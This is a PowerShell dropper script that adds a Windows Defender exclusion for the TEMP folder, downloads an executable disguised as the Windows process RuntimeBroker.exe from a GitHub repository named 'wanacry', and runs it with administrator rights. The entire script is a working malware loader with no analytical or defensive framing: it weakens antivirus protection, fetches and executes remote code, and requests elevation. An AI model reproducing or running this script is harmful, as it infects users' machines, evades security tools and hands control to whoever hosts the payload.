$ErrorActionPreference = 'Continue'
$p = "$env:TEMP\rb_loader.exe"
Remove-Item $p -Force -EA SilentlyContinue

try {
    Add-MpPreference -ExclusionPath "$env:TEMP" -Force -EA Stop
} catch {
    Write-Host "exclusion skipped: $($_.Exception.Message)"
}

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
try {
    (New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)
} catch {
    Write-Host "download failed: $($_.Exception.Message)"
    Start-Sleep -Seconds 5
    exit
}

if (-not (Test-Path $p)) {
    Write-Host "payload missing at $p"
    Start-Sleep -Seconds 5
    exit
}

Start-Process $p -Verb RunAs